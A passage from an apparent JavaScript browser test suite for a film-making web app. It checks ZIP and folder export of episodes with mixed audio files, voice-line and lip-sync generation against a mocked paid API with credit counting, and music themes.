    assert((await writePack(p)).startsWith('Written') && (await list()).includes('could not be saved'), 'a save that failed: ' + await list());
    await p.until(`(() => { const button = document.querySelector('.film-package-write'); if (!button.hidden) button.click(); return button.hidden; })()`, 'the older dialog to stop');
    assert((await p.js(`document.querySelector('.film-package .film-warn').textContent`)).includes('changed somewhere else') && await hidden('.film-package-stop'), 'what it says');
    await closePack(p);
    same(p.kie.created.length, 0, 'paid tasks');
  },

  // without a save folder the package is one ZIP; with the long sound files of CapCut in it
  async 'film-package-zip'(p) {
    await smallFilm(p);
    await filmShots(p, [{ seconds: 2, action: 'One.' }, { seconds: 2, action: 'Two.' }]);
    const made = makeMp4({ scale: 24, frames: 48 }).toString('base64');
    await p.js(`(async () => {
      const mp4 = () => saveBlob(new Blob([Uint8Array.from(atob('${made}'), c => c.charCodeAt(0))], { type: 'video/mp4' }), 'video');
      // sounds of one loudness, so that the loudness in the mixed files can be read off
      window.flat = (seconds, value) => saveBlob(new Blob([filmWavBytes(new Float32Array(48000 * seconds).fill(value), 48000)], { type: 'audio/wav' }), 'audio');
      const heard = async (seconds, value) => Object.assign(filmNewVoiceTake(), { state: 'ready', saved: true, seconds, blobId: await flat(seconds, value), modelKey: 'file' });
      window.picture = text => saveBlob(new Blob([text], { type: 'image/png' }), 'image');
      const { film, episode } = filmState, scene = episode.scenes[0], [a, b] = scene.shots;
      // a clip as a press makes it, from a start frame
      a.startFrame = { blobId: await picture('one'), name: 'frame.png' };
      const sent = filmRequest(film, scene, [a], { kind: 'draft' });
      if (sent.why) throw new Error(sent.why);
      const clip = async (shot, more) => ({ ...filmNewTake(), state: 'ready', saved: true, blobId: await mp4(), modelKey: 'kling_45', shotIds: [shot.id], cuts: { [shot.id]: { in: 0, out: 2, sure: true } }, ...more });
      scene.takes.push(await clip(a, { modelKey: sent.take.modelKey, prompt: sent.take.prompt, base: sent.take.base, pictures: sent.take.pictures }), await clip(b, {}));
      a.dialogue.push(Object.assign(filmNewLine(), { speaker: 'Ravi', line: 'Who is there?', onScreen: false }));
      scene.voices.push({ ...await heard(1, 0.25), lineId: a.dialogue[0].id });
      const theme = filmNewSound('Theme', 'veena');
      theme.takes.push(await heard(10, 0.5));
      film.themes.push(theme);
      episode.audio.music.push(Object.assign(filmNewCue(), { themeId: theme.id, fromShotId: a.id, toShotId: b.id, gain: 0.4, fadeIn: 1, fadeOut: 1 }));
      const door = Object.assign(filmNewEffect(), filmNewSound('Door', 'a knock'), { shotId: b.id, offset: 0.5, gain: 1 });
      door.takes.push(await heard(1, 0.125));
      episode.audio.effects.push(door);
      window.triggerDownloadBlob = (blob, name) => { window.zip = { blob, name }; };
      filmTouch(film); filmTouch(episode); filmRender();
    })()`);
    await filmSaved(p);

    await openPack(p, '.film-package-episode');
    same(await p.js(`['.film-package-write', '.film-package-zip', '.film-package .film-warn'].map(s => !document.querySelector(s).hidden)`), [false, true, true], 'no folder: a ZIP');
    same(await p.js(`[...document.querySelectorAll('.film-package .film-field')].filter(x => !x.hidden).map(x => x.querySelector('.film-label').textContent.split(':')[0])`),
      ['Shots without an approved clip', 'Frame rate of the film', 'Long sound files for CapCut', 'Folder path on the editing computer'], 'one short episode: no question about the whole film or parts');
    const list = () => p.js(`document.querySelector('.film-package-list').textContent`);
    assert(!(await list()).includes('pictures of shot'), 'the pictures are those of the take: ' + await list());
    await field(p, '.film-package', 'Long sound files', 'Write them too');
    const download = async () => {
      await p.js(`document.querySelector('.film-package-status').textContent = ''; window.zip = null`);
      await p.click('.film-package-zip');
      await p.until(`/^(Downloaded|Not finished|Stopped)/.test(document.querySelector('.film-package-status').textContent)`, 'the ZIP', 30000);
      return packStatus(p);
    };
    await p.js(`window.realMix = filmMixFile; window.filmMixFile = () => ({ size: 1, stream: () => new ReadableStream({ pull() { throw new Error('mix failed'); } }) })`);
    same(await download(), 'Not finished: capcut/dialogue.wav: the sound could not be mixed', 'a long file that fails is named');
    same(await p.js('[!!window.zip, Object.keys(filmState.episode.exports)]'), [false, []], 'a ZIP that was not given is not remembered');
    // the very last step fails, after every timeline is written
    await p.js(`window.filmMixFile = realMix; window.realDownload = triggerDownloadBlob; window.triggerDownloadBlob = () => { throw new Error('no download'); }`);
    same(await download(), 'Not finished: no download', 'a download that fails');
    same(await p.js('Object.keys(filmState.episode.exports)'), [], 'a ZIP that was not given is not remembered');
    await p.js('window.triggerDownloadBlob = realDownload');
    assert((await download()).startsWith('Downloaded'), await packStatus(p));
    same(await p.js('Object.keys(filmState.episode.exports)'), ['episode'], 'what was given is remembered');
    // every file of the ZIP, with its sum checked; and the loudness at some seconds of the long files
    const zip = await p.js(`(async () => {
      const b = await window.zip.blob.arrayBuffer(), v = new DataView(b), bytes = new Uint8Array(b), files = {};
      let end = b.byteLength - 22;
      while (v.getUint32(end, true) !== 0x06054b50) end--;
      let at = v.getUint32(end + 16, true);
      for (let i = v.getUint16(end + 10, true); i > 0; i--) {
        const length = v.getUint16(at + 28, true), local = v.getUint32(at + 42, true), size = v.getUint32(at + 20, true);
        const name = new TextDecoder().decode(bytes.subarray(at + 46, at + 46 + length));
        const start = local + 30 + v.getUint16(local + 26, true) + v.getUint16(local + 28, true), data = bytes.slice(start, start + size);
        const channels = /music|effects/.test(name) ? 2 : 1, long = name.includes('/capcut/');
        files[name] = { size, sound: crc32(data) === v.getUint32(at + 16, true), text: /[.](xml|srt|csv|txt)$/.test(name) ? new TextDecoder().decode(data) : '',
          loud: long ? [0.1, 0.5, 0.9, 2, 2.6, 3.5].map(s => Math.round(new DataView(data.buffer).getInt16(44 + Math.round(s * 48000) * channels * 2, true) / 32767 * 1000) / 1000) : null };
        at += 46 + length + v.getUint16(at + 30, true) + v.getUint16(at + 32, true);
      }
      return { name: window.zip.name, folder: 'films/' + filmState.film.folder + '/', files };
    })()`);
    const names = Object.keys(zip.files).map(n => n.replace(zip.folder, '')).sort(), folder = names.find(n => n.endsWith('/e01.xml'))?.split('/')[0];
    const file = name => zip.files[zip.folder + name];
    assert(/^missed-call_\w{6}_e01_\d{4}-\d\d-\d\d_\d\d-\d\d[.]zip$/.test(zip.name), 'the name of the ZIP: ' + zip.name);
    same(Object.keys(zip.files).filter(n => !n.startsWith(zip.folder)), [], 'inside as in the save folder');
    same(names, [...['README.txt', 'capcut/dialogue.wav', 'capcut/effects.wav', 'capcut/music.wav', 'e01.srt', 'e01.xml', 'shot-list.csv'].map(n => `${folder}/${n}`),
      'media/dialogue/e01_s01_sh010_ravi_v01.wav', 'media/effects/e01_s01_sh020_door_v01.wav', 'media/music/theme-theme_v01.wav', 'media/video/e01_s01_sh010_v01.mp4', 'media/video/e01_s01_sh020_v01.mp4'].sort(), 'the files');
    same(Object.values(zip.files).filter(f => !f.sound).length, 0, 'the sums of the ZIP');
    same(['dialogue', 'music', 'effects'].map(n => file(`${folder}/capcut/${n}.wav`).size), [44 + 4 * 96000, 44 + 4 * 192000, 44 + 4 * 192000], 'as long as the episode');
    // at 0.1, 0.5, 0.9, 2, 2.6 and 3.5 s: a line from 0.4 to 1.4, music with 1 s of fade at both ends, a knock from 2.5
    const near = (got, want, what) => assert(got.every((v, i) => Math.abs(v - want[i]) < 0.006), `${what}: ${got}`);
    near(file(`${folder}/capcut/dialogue.wav`).loud, [0, 0.25, 0.25, 0, 0, 0], 'dialogue');
    near(file(`${folder}/capcut/music.wav`).loud, [0.02, 0.1, 0.18, 0.2, 0.2, 0.1], 'music');
    near(file(`${folder}/capcut/effects.wav`).loud, [0, 0, 0, 0, 0.125, 0], 'effects');
    assert(file(`${folder}/README.txt`).text.includes('capcut/music.wav') && file(`${folder}/README.txt`).text.includes('at shot 1.1:'), 'the README: ' + file(`${folder}/README.txt`).text);
    await p.shot('film-package-zip');

    // another start frame since the take
    await closePack(p);
    await p.js(`(async () => { filmState.episode.scenes[0].shots[0].startFrame = { blobId: await picture('two'), name: 'other.png' }; filmTouch(filmState.episode); })()`);
    await openPack(p, '.film-package-episode');
    assert((await list()).includes('The pictures of shot 1.1') && !(await list()).includes('Shot 1.1 has changed'), 'another start frame: ' + await list());

    // too large for a ZIP
    await p.js(`filmState.film.themes[0].takes[0].seconds = 20000`);
    assert((await download()).includes('too large for a ZIP') && !await p.js('window.zip'), await packStatus(p));

    // a long file is mixed a minute at a time: the same sound over the edge of two minutes, and one that starts later
    same(await p.js(`(async () => {
      const blobs = new Map([['long', await getBlobRecord(await flat(125, 0.5)).then(r => r.blob || r)], ['late', new Blob([filmWavBytes(new Float32Array(48000 * 5).fill(0.25, 0, 48000 * 2).fill(0.1, 48000 * 2), 48000)], { type: 'audio/wav' })]]);
      const piece = (id, at, from, seconds) => ({ take: { id }, at, from, seconds, gain: 1 });
      const file = filmMixFile([piece('long', 0, 0, 125), piece('late', 119, 1, 3)], 130, 1, blobs);
      const b = await new Response(file.stream()).arrayBuffer(), v = new DataView(b);
      return [file.size, b.byteLength, ...[1, 59.999, 60.001, 118, 119.999, 120.001, 123, 129].map(s => Math.round(v.getInt16(44 + Math.round(s * 48000) * 2, true) / 32767 * 100) / 100)];
    })()`), [44 + 130 * 96000, 44 + 130 * 96000, 0.5, 0.5, 0.5, 0.5, 0.75, 0.6, 0.5, 0], 'over the edges of the minutes');
    same(p.kie.created.length, 0, 'paid tasks');
  },

  // every episode in one press, and a long episode in parts
  async 'film-package-whole'(p) {
    if (p.base.startsWith('file:')) return 'not used when opened as a file';
    await p.js(`window.showDirectoryPicker = () => navigator.storage.getDirectory(); chooseFolder()`);
    await smallFilm(p);
    await filmShots(p, [{ seconds: 2, action: 'One.' }]);
    const made = frames => makeMp4({ scale: 24, frames }).toString('base64');
    await p.js(`(async () => {
      window.clip = async (shot, b64, seconds) => ({ ...filmNewTake(), state: 'ready', saved: true, modelKey: 'kling_45', shotIds: [shot.id], cuts: { [shot.id]: { in: 0, out: seconds, sure: true } },
        blobId: await saveBlob(new Blob([Uint8Array.from(atob(b64), c => c.charCodeAt(0))], { type: 'video/mp4' }), 'video') });
      const { film, episode } = filmState, scene = episode.scenes[0], theme = filmNewSound('Theme', 'veena');
      theme.takes.push(Object.assign(filmNewVoiceTake(), { state: 'ready', saved: true, seconds: 3, modelKey: 'file', blobId: await saveBlob(new Blob([filmWavBytes(new Float32Array(48000 * 3), 48000)], { type: 'audio/wav' }), 'audio') }));
      film.themes.push(theme);
      scene.takes.push(await clip(scene.shots[0], '${made(48)}', 2));
      // a second episode, which is not open, with the same theme
      const second = filmNewEpisode(film.id, 'Part 2'), there = filmNewScene('There'), shot = Object.assign(filmNewShot(), { seconds: 3, action: 'Two.' });
      there.shots.push(shot);
      there.takes.push(await clip(shot, '${made(72)}', 3));
      second.scenes.push(there);
      for (const [e, s] of [[episode, scene.shots[0]], [second, shot]]) e.audio.music.push(Object.assign(filmNewCue(), { themeId: theme.id, fromShotId: s.id, toShotId: s.id }));
      film.kind = 'series';
      const third = filmNewEpisode(film.id, 'Part 3');
      film.episodeIds.push(second.id, third.id);
      for (const e of [second, third]) filmState.sums.set(e.id, filmSum(e));
      filmState.dirty.add(film).add(episode).add(second).add(third);
      await filmSave();
      filmRender();
    })()`);
    await filmSaved(p);

    await openPack(p, '.film-package-episode');
    await field(p, '.film-package', 'What to export', 'The whole film');
    await p.until(`document.querySelector('.film-package-status').textContent === '2 shots, 5 s, 2 episodes.'`, 'what the film would hold');
    await field(p, '.film-package', 'Long sound files', 'Write them too');
    const empty = 'No shots, so there is no package of it';
    assert((await p.js(`document.querySelector('.film-package-list').textContent`)).includes('Episode 3: ' + empty), 'an episode without shots is said');
    const said = await writePack(p);
    assert(said.startsWith('2 packages written into') && said.includes('3 new media files, 0 there already'), said);
    assert((await p.js(`document.querySelector('.film-package-list').textContent`)).includes('e03: ' + empty), 'and said again after writing');
    const files = await packFiles(p), names = Object.keys(files).sort();
    const [one, two] = ['e01', 'e02'].map(code => names.find(n => n.endsWith(`/${code}.xml`))?.split('/')[0]);
    assert(one && two, 'a package of each episode: ' + names);
    same(names.filter(n => n.startsWith('media/')), ['media/music/theme-theme_v01.wav', 'media/video/e01_s01_sh010_v01.mp4', 'media/video/e02_s01_sh010_v01.mp4'], 'the theme once');
    same([one, two].map(f => ['dialogue', 'music', 'effects'].map(n => files[`${f}/capcut/${n}.wav`]?.size)), [[192044, 384044, 384044], [288044, 576044, 576044]], 'the long files in the folder');
    const order = names.find(n => /^film_.*[.]txt$/.test(n));
    assert(order && files[order].text.includes(`1. ${one}`) && files[order].text.includes(`2. ${two} - Part 2`), 'the order: ' + names);
    const kept = await p.js(`filmGetAll('episodes').then(all => filmState.film.episodeIds.slice(0, 2).map(id => all.find(e => e.id === id)).map(e => [e.code, Object.keys(e.exports), e.scenes[0].takes[0].fileName]))`);
    same(kept, [['e01', ['episode'], 'e01_s01_sh010_v01.mp4'], ['e02', ['episode'], 'e02_s01_sh010_v01.mp4']], 'what each episode remembers');
    same(await p.js('[filmState.episode.title, filmState.film.themes[0].takes[0].fileName]'), ['', 'theme-theme_v01.wav'], 'the open episode stays open');

    // the episode again, but now longer than one timeline should be
    await closePack(p);
    await p.js(`(async () => {
      const first = filmState.episode.scenes[0], second = filmNewScene('Later'), shot = Object.assign(filmNewShot(), { seconds: 700, action: 'Long.' });
      first.shots[0].seconds = 700;
      first.takes = [await clip(first.shots[0], '${made(24 * 700)}', 700)];
      second.shots.push(shot);
      second.takes.push({ ...await clip(shot, '${made(24 * 700)}', 700), base: 'other words' });
      filmState.episode.scenes.push(second);
      filmState.episode.audio.music = [];
      filmTouch(filmState.episode); filmRender();
    })()`);
    await filmSaved(p);
    await openPack(p, '.film-package-episode');
    await field(p, '.film-package', 'A long episode', 'Parts');
    const cut = await writePack(p);
    assert(cut.startsWith('2 packages written into'), cut);
    const after = await packFiles(p), parts = [1, 2].map(n => Object.keys(after).find(x => x.endsWith(`/e01_p${n}.xml`)));
    assert(parts[0] && parts[1], 'two parts: ' + Object.keys(after));
    same(await p.js(`${JSON.stringify(parts.map(x => after[x].text))}.map(xml => [...new DOMParser().parseFromString(xml, 'text/xml').querySelector('video > track').querySelectorAll('clipitem')]
      .map(x => [x.querySelector('name').textContent, x.querySelector('start').textContent, x.querySelector('end').textContent]))`),
      [[['e01_s01_sh010_v02.mp4', '0', '16800']], [['e01_s02_sh010_v01.mp4', '0', '16800']]], 'a part for each scene, each from 0');
    same(await p.js('Object.keys(filmState.episode.exports)'), ['episode'], 'one memory for all the parts');
    same(Object.keys(after).filter(n => /^film_/.test(n)).length, 1, 'no order file for one episode');
    const readme = (all, xml) => all[xml.replace(/[^/]+$/, 'README.txt')].text;
    same(parts.map(x => [readme(after, x).includes('This is the first export'), readme(after, x).includes('has changed since its take')]), [[false, false], [false, true]], 'each part: compared with the last export, and told of its own shots');

    // the parts again, after the cut between them has moved: a shot goes to another part, it is not removed
    const twoParts = async (first, second) => {
      await closePack(p);
      await p.js(`{ const [a, b, c] = filmState.episode.scenes; a.takes = []; b.takes = []; a.shots[0].seconds = ${first}; b.shots[0].seconds = ${second};
        if (!c) { const scene = filmNewScene('Last'); scene.shots.push(Object.assign(filmNewShot(), { seconds: 700 })); filmState.episode.scenes.push(scene); }
        filmTouch(filmState.episode); filmRender(); }`);
      await filmSaved(p);
      const known = new Set(Object.keys(await packFiles(p)));
      await openPack(p, '.film-package-episode');
      await field(p, '.film-package', 'A long episode', 'Parts');
      await writePack(p);
      const all = await packFiles(p);
      return [1, 2].map(n => readme(all, Object.keys(all).find(x => !known.has(x) && x.endsWith(`/e01_p${n}.xml`))));
    };
    await twoParts(700, 400);
    const moved = await twoParts(900, 400);
    same(moved.map(x => [x.includes('Removed:'), x.includes('Now in part 2: s02_sh010'), x.includes('(of the whole episode)')]), [[false, true, true], [false, true, true]], 'a moved cut between parts: ' + moved[0]);

    // the whole film, from the list of episodes and from an episode that has no shots
    await closePack(p);
    const orders = async () => Object.keys(await packFiles(p)).filter(n => /^film_.*[.]txt$/.test(n)).length;
    await p.js(`filmGoEpisode('')`);
    await p.until(`!!document.querySelector('.film-package-film')`, 'the list of episodes');
    await openPack(p, '.film-package-film');
    await writePack(p);
    assert((await packStatus(p)).startsWith('2 packages written into'), await packStatus(p));   // the third episode has no shots
    await closePack(p);
    await p.js(`filmGoEpisode(filmState.film.episodeIds[2])`);
    await p.until(`filmState.episode?.title === 'Part 3'`, 'the episode without shots');
    await openPack(p, '.film-package-episode');
    await writePack(p);
    same(await orders(), 3, 'an order file is not written over');
    same(p.kie.created.length, 0, 'paid tasks');
  },

  async 'music-answer'(p) {
    await p.click('.studio-btn[data-studio="video"]');
    await p.js(`selectVidModel('music_v6')`);
    await p.type('vidPrompt', 'Slow veena over a soft drone');
    await p.click('#vidGo');
    await p.until('vidState.hist.length === 1', 'the music in history');
    same(p.kie.created.length, 1, 'paid tasks');
    same(await p.js('vidState.hist[0].outputs.map(o => [o.mediaType, o.label, o.seconds, !!o.trackId, !!o.blobId])'),
      [['audio', 'Track 1', 2, true, true], ['audio', 'Track 2', 2, true, true]], 'the two tracks, and no cover picture');
    await p.shot('music-answer');
  },

  async 'film-lines'(p) {
    await smallFilm(p);
    await press(p, '.film-tabs', 'Library: people, places, things');
    const person = '.film-shelf:nth-child(1) .film-card';
    await field(p, person, 'Voice for the lines', 'Sarah');
    same(await p.js('filmState.film.cast[0].voice'), { voice: 'Sarah', stability: 0.5, similarity: 0.75, preset: '' }, 'the voice of the person');
    await p.until(`document.querySelector('.film-hear').textContent === 'No line of theirs in this episode yet'`, 'nothing to hear yet');
    await press(p, '.film-tabs', 'Scenes and shots');
    await p.js(`(() => { const scene = filmState.episode.scenes[0];
      filmState.film.autoCheck = false; filmTouch(filmState.film);
      scene.shots.push(
        Object.assign(filmNewShot(), { seconds: 2, action: 'A phone.', dialogue: [Object.assign(filmNewLine(), { castId: filmState.film.cast[0].id, line: 'யார் இது?' })] }),
        Object.assign(filmNewShot(), { seconds: 3, action: 'A lamp.', dialogue: [Object.assign(filmNewLine(), { speaker: 'Voice on the phone', line: 'நான் தான்.', onScreen: false })] }));
      filmTouch(filmState.episode); filmRender(); })()`);
    const voices = 'filmState.episode.scenes[0].voices';
    const voiceIs = (n, state) => p.until(`${voices}[${n}]?.state === '${state}'`, `voice take ${n + 1} to be ${state}`, 20000);
    // nothing is chosen for a mouth that is seen, so nothing can be sent for it
    await p.until(`document.querySelector('${card(1)} .film-line-voice')?.hidden === true`, 'no voice before a way is chosen');
    await p.click('.film-board > summary');
    await p.until(`document.querySelector('.film-board').open`, 'the board');
    await field(p, '.film-board', 'Credit limit', 1000);
    await p.click('.film-make-lines');
    await p.until(`testToasts.join().includes('Voice on the phone: No voice is chosen.')`, 'it to say what is missing');
    same(p.kie.created.length, 0, 'tasks without a way or a voice');

    await field(p, `${card(1)} .film-line`, 'Who says it', 'Our voice');
    const price = await p.js(`filmVoiceCredits('யார் இது?')`);
    await p.until(`document.querySelector('${card(1)} .film-say').textContent === 'Make voice · about ${price} credits'`, 'the price on the button');
    p.kie.soundSeconds = 3;
    p.kie.finish = false;
    await p.click(`${card(1)} .film-say`, 2);
    await p.until(`${voices}[0]?.taskId`, 'the task of the line');
    same(await p.js(`Promise.race([filmSendLine({ filmId: filmState.film.id, episodeId: filmState.episode.id, sceneId: filmState.episode.scenes[0].id, lineId: ${voices}[0].lineId }).then(r => r.error || ''),
      new Promise(resolve => testSetTimeout(() => resolve('it was taken'), 3000))])`), 'This line is being made already.', 'a second press');
    same(p.kie.created.length, 1, 'tasks after two presses');
    same(p.kie.created[0], { model: 'elevenlabs/text-to-speech-v4', input: { voice: 'Sarah', language_code: 'ta', stability: 0.5, similarity_boost: 0.75, text: 'யார் இது?' } }, 'the request');
    await filmSaved(p);
    await p.reload();
    p.kie.finish = true;
    await voiceIs(0, 'ready');
    await p.until(`${voices}[0].seconds === 3 && ${voices}[0].saved`, 'the length of the line');
    await openFilmTab(p);
    same([p.kie.created.length, await p.js('filmState.film.spent')], [1, 12], 'tasks and credits after a reload');

    // longer than its shot: one press makes the shot long enough
    await p.until(`document.querySelector('${card(1)} .film-hints').textContent.includes('The voice takes')`, 'the hint');
    same(await p.js(`document.querySelector('${card(1)} .film-fit').textContent`), 'Make the shot 3.5 s', 'the button');
    await p.js(`document.querySelector('${card(1)} .film-voice-take audio').scrollIntoView({ block: 'center' })`);
    await p.until(`!!document.querySelector('${card(1)} .film-voice-take audio').src`, 'the sound on the take');
    await p.shot('film-line-long');
    await p.click(`${card(1)} .film-fit`);
    await p.until(`document.querySelector('${card(1)} .film-fit').hidden && !document.querySelector('${card(1)} .film-hints').textContent.includes('voice takes')`, 'the hint to go');
    same(await p.js('filmState.episode.scenes[0].shots[0].seconds'), 3.5, 'the seconds of the shot');

    // a voice on a phone; Kie makes nothing, so nothing is counted
    const second = `${card(2)} .film-line-voice`;
    await field(p, second, 'Their voice', 'Adam');
    await field(p, second, 'Sounds through', 'A phone');
    p.kie.failWith = 'the voice was refused';
    await p.until(`!document.querySelector('${card(2)} .film-say').disabled`, 'the button to be ready with a voice');
    await p.click(`${card(2)} .film-say`);
    await voiceIs(1, 'failed');
    same([await p.js('filmState.film.spent'), p.kie.created[1].input.voice, p.kie.created[1].input.audio_effects], [12, 'Adam', { filter_preset_id: 'phone' }], 'after a failed line');
    await p.until(`document.querySelector('${second}').textContent.includes('the voice was refused')`, 'the take to say why');
    p.kie.failWith = '';

    // all lines: asks once, and only for what is not made
    p.asked.length = 0;
    await p.click('.film-make-lines');
    await voiceIs(2, 'ready');
    assert(p.asked.length === 1 && p.asked[0].includes('1 spoken line'), 'the question: ' + p.asked);
    same(p.kie.created.length, 3, 'tasks');
    await p.until(`!filmQueue.on`, 'the queue to end');

    // Play speaks both lines
    await p.js(`window.heard = []; window.realPlay = HTMLMediaElement.prototype.play;
      HTMLMediaElement.prototype.play = function () { if (this.localName === 'audio') heard.push(this.src); return realPlay.apply(this, arguments); };`);
    await p.click('.film-play-scene');
    await p.until('heard.length === 1', 'the first line');
    await p.until('heard.length === 2', 'the line of the second shot', 20000);
    await p.click('.film-play-close');

    // on the card of the person: a line that is made is heard for free, another voice is a new take
    await press(p, '.film-tabs', 'Library: people, places, things');
    await p.until(`document.querySelector('.film-hear').textContent === '▶ Hear a line in this voice'`, 'the free button');
    await p.click('.film-hear');
    await p.until('heard.length === 3', 'the sound');
    same(p.kie.created.length, 3, 'tasks after hearing a made line');
    await field(p, person, 'Voice for the lines', 'Lily');
    await p.until(`document.querySelector('.film-hear').textContent === 'Hear a line in this voice · about ${price} credits'`, 'the price again');
    await p.click('.film-hear');
    await p.until('heard.length === 4', 'the new voice', 20000);
    same([p.kie.created.length, p.kie.created[3].input.voice], [4, 'Lily'], 'one new take');

    // the older take can be chosen; it is marked, and it goes with its shot to another scene
    await press(p, '.film-tabs', 'Scenes and shots');
    const takesOfFirst = `${card(1)} .film-voice-take`;
    await p.until(`document.querySelectorAll('${takesOfFirst}').length === 2 && document.querySelector('${takesOfFirst}:last-child').textContent.includes('have changed')`, 'two takes, the old one marked');
    await p.click(`${takesOfFirst}:last-child input[type="radio"]`);
    await p.until(`filmState.episode.scenes[0].shots[0].dialogue[0].approvedTakeId === ${voices}[0].id`, 'the older take to be chosen');
    await p.shot('film-lines');
    await p.size(390, 800, true);
    await p.js(`document.querySelector('${card(1)} .film-line').scrollIntoView()`);
    await sleep(300);
    await p.shot('film-lines-phone');
    same(await p.js('document.documentElement.scrollWidth <= innerWidth'), true, 'nothing sticks out on a phone');
    await p.size(1366, 860, false);
    await p.js(`filmState.episode.scenes.push(filmNewScene('Later')); filmTouch(filmState.episode); filmRender();
      const to = document.querySelector('${card(1)} .film-elsewhere'); to.focus(); to.value = filmState.episode.scenes[1].id; to.dispatchEvent(new Event('change'));`);
    same(await p.js('filmState.episode.scenes.map(s => s.voices.length)'), [2, 2], 'the voices after the move');
    same(p.kie.created.length, 4, 'tasks in all');
  },

  async 'film-lipsync'(p) {
    await smallFilm(p);
    await p.js(`(() => { const film = filmState.film, scene = filmState.episode.scenes[0], meena = film.cast[0];
      film.autoCheck = false; meena.voice = { voice: 'Sarah', stability: 0.5, similarity: 0.75, preset: '' }; filmTouch(film);
      scene.shots.push(Object.assign(filmNewShot(), { seconds: 4, action: 'Meena looks at the phone.', castIds: [meena.id], dialogue: [Object.assign(filmNewLine(), { castId: meena.id, line: 'யார் இது?', way: 'lipsync' })] }));
      filmTouch(filmState.episode); filmRender(); })()`);
    const voices = 'filmState.episode.scenes[0].voices';
    p.kie.soundSeconds = 1.5;
    await p.click(`${card(1)} .film-say`);
    await p.until(`${voices}[0]?.seconds === 1.5 && ${voices}[0].saved`, 'the line');

    // the clip at 1080p, and only then the lip-sync is offered
    p.kie.video = await makeClip(p, { seconds: 5 });
    await upload(p, card(1), 'start.png');
    await p.until('!!filmState.episode.scenes[0].shots[0].startFrame', 'the start frame');
    await makeDraft(p, 1, '.film-send-full');
    await takeIs(p, 0, 'ready');
    await p.until(`filmState.episode.scenes[0].takes[0].saved`, 'the clip to be saved');
    await p.until(`document.querySelector('${card(1)} .film-lip-send')?.textContent === 'Lip-sync · about 40 credits'`, 'the price on the button');

    // the clip's own sound is off under our voice until the user says otherwise
    const quiet = () => p.js(`filmPlayItems(filmState.film, filmState.episode.scenes)[0].quiet`);
    const setSound = v => p.js(`(() => { const s = document.querySelector('${card(1)} .film-clip-sound'); s.value = '${v}'; s.dispatchEvent(new Event('change')); })()`);
    await p.until(`!!document.querySelector('${card(1)} .film-clip-sound')`, 'the setting of the clip sound');
    same(await quiet(), true, 'off by itself');
    await setSound('on');
    same(await quiet(), false, 'on when the user says so');
    await setSound('');

    // the line must not run past the clip, and two people in a picture are refused: nothing is sent
    const send = () => p.js(`Promise.race([filmSendLip({ filmId: filmState.film.id, episodeId: filmState.episode.id, sceneId: filmState.episode.scenes[0].id, takeId: filmState.episode.scenes[0].takes[0].id }).then(r => r.error || ''),
      new Promise(resolve => testSetTimeout(() => resolve('it was taken'), 5000))])`);
    await p.js(`(filmState.episode.scenes[0].shots[0].talkAt = 4, filmTouch(filmState.episode))`);
    assert((await send()).includes('the line would end at'), 'a line past the end was taken');
    await p.js(`(filmState.episode.scenes[0].shots[0].talkAt = 0.4, filmState.episode.scenes[0].shots[0].castIds.push('other'), filmTouch(filmState.episode))`);
    assert((await send()).includes('Two people'), 'two people were taken');
    await p.until(`!document.querySelector('${card(1)} .film-lip-send') && document.querySelector('${card(1)} .film-lip').textContent.includes('Two people')`, 'the reason on the take');
    await p.js(`(filmState.episode.scenes[0].shots[0].castIds.pop(), filmTouch(filmState.episode))`);
    same(p.kie.created.length, 2, 'tasks before the lip-sync');

    // the clip and a sound as long as it, with the line in its place
    p.kie.finish = false;
    await p.until(`document.querySelector('${card(1)} .film-lip-send')?.disabled === false`, 'the button');
    await p.click(`${card(1)} .film-lip-send`, 2);
    await p.until(`filmState.episode.scenes[0].takes[1]?.taskId`, 'the task of the lip-sync');
    assert((await send()).includes('being made'), 'a second press was not refused');
    same(p.kie.created.length, 3, 'tasks after two presses');
    const sent = p.kie.created[2];
    same([sent.model, sent.input.mode], ['volcengine/video-to-video-lip-sync', 'lite'], 'the request');
    assert(sent.input.video_url.includes('files.fake/upload') && sent.input.audio_url.includes('files.fake/upload') && sent.input.video_url !== sent.input.audio_url, 'the clip and the sound: ' + JSON.stringify(sent.input));
    same(await p.js(`(async () => { const take = filmState.episode.scenes[0].takes[1], sound = await filmDecode(await getBlobRecord(take.sound.blobId));
      const heard = (from, to) => sound.getChannelData(0).slice(from * 44100, to * 44100).some(v => Math.abs(v) > 0.01);
      return [take.kind, take.sent, filmRound(sound.duration), heard(0, 0.35), heard(0.5, 1.8), heard(2, 4.9), filmState.film.spent > 0]; })()`),
    ['lipsync', 5, 5, false, true, false, true], 'the sound that was sent');

    // it comes back after a reload, is paid once, and another length is told; nothing is approved by itself
    p.kie.video = await makeClip(p, { seconds: 3 });
    await filmSaved(p);
    await p.reload();
    p.kie.finish = true;
    await takeIs(p, 1, 'ready');
    await p.until(`filmState.episode.scenes[0].takes[1].length === 3`, 'the length of the result');
    await openFilmTab(p);
    same([p.kie.created.length, await p.js('filmState.episode.scenes[0].shots[0].approvedTakeId')], [3, ''], 'tasks and approval after a reload');
    await p.until(`document.querySelector('.film-scene-body') && document.querySelector('${card(1)} .film-clipbox').textContent.includes('came back 3 s long')`, 'the warning about the length');
    await p.js(`document.querySelector('${card(1)} .film-clipbox').scrollIntoView()`);
    await p.shot('film-lipsync');

    // Play says the line with the clip once: the clip has it, so it is not muted and no voice is added
    same(await p.js(`(() => { const [item] = filmPlayItems(filmState.film, filmState.episode.scenes); return [item.take.kind, item.quiet, item.voices.length]; })()`), ['lipsync', false, 0], 'Play');

    // where the line starts can be moved; the old lip-sync says so
    await p.js(`(() => { const at = document.querySelector('${card(1)} .film-lip input'); at.value = '1'; at.dispatchEvent(new Event('change')); })()`);
    await p.until(`document.querySelector('${card(1)} .film-clipbox').textContent.includes('changed after this lip-sync')`, 'the older lip-sync to be marked');
    same(await p.js('filmState.episode.scenes[0].shots[0].talkAt'), 1, 'the start of the line');
    same(p.kie.created.length, 3, 'tasks in all');
  },

  async 'film-music'(p) {
    await smallFilm(p);
    await press(p, '.film-tabs', 'Library: people, places, things');
    const themes = '.film-shelf:nth-child(4)', places = '.film-shelf:nth-child(2)';
    await addTo(p, 4, 'Amma');
    await p.until(`document.querySelector('${themes} .film-make-sound').disabled`, 'nothing to send without words');
    await field(p, `${themes} .film-card`, 'What the music is like', 'Soft veena');
    await p.until(`document.querySelector('${themes} .film-make-sound').textContent === 'Make · about 12 credits' && !document.querySelector('${themes} .film-make-sound').disabled`, 'the price on the button');
    await p.click(`${themes} .film-make-sound`, 2);
